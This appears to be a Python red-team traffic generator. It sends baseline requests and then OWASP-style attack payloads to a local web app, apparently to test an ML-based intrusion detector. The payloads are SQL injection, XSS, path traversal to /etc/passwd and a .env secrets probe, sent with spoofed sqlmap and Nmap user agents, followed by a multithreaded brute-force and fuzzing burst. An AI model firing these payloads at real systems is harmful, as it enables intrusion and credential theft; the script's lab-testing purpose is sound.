import time
from concurrent.futures import ThreadPoolExecutor
import requests

TARGET = "http://127.0.0.1:8080"

def fire(method, path, headers=None, json_body=None):
    try:
        r = requests.request(method, f"{TARGET}{path}", headers=headers, json=json_body, timeout=4)
        return r.status_code
    except Exception:
        return 0

def main():
    print("[*] Phase 1: Sending normal baseline user traffic...")
    for _ in range(15):
        fire("GET", "/")
        fire("GET", "/rest/products/search?q=apple")
        time.sleep(0.15)

    print("[*] Phase 2: Launching OWASP Top 10 Red Team payloads...")
    attacks = [
        ("GET", "/rest/products/search?q=' OR 1=1--", {"User-Agent": "Mozilla/5.0"}),
        ("GET", "/rest/products/search?q=<script>alert('XSS')</script>", {"User-Agent": "Mozilla/5.0"}),
        ("GET", "/ftp/../../etc/passwd", {"User-Agent": "Mozilla/5.0"}),
        ("GET", "/.env", {"User-Agent": "Nmap Scripting Engine"}),
        ("GET", "/admin", {"User-Agent": "sqlmap/1.8"}),
    ]
    for method, path, hdrs in attacks:
        code = fire(method, path, headers=hdrs)
        print(f"    -> Sent {method} {path} (HTTP {code})")
        time.sleep(0.3)

    print("[*] Phase 3: Launching 12-thread high-velocity brute-force/fuzzing burst (Testing M4 multi-core + ML)...")
    t0 = time.time()
    paths = [f"/api/Users/{i}" for i in range(120)] + [f"/rest/user/login?attempt={i}" for i in range(120)]
    with ThreadPoolExecutor(max_workers=12) as pool:
        results = list(pool.map(lambda p: fire("GET", p), paths))
    elapsed = time.time() - t0
    print(f"[+] Completed {len(results)} concurrent attack requests in {elapsed:.2f}s ({len(results)/elapsed:.1f} req/sec)!")

if __name__ == "__main__":
    main()
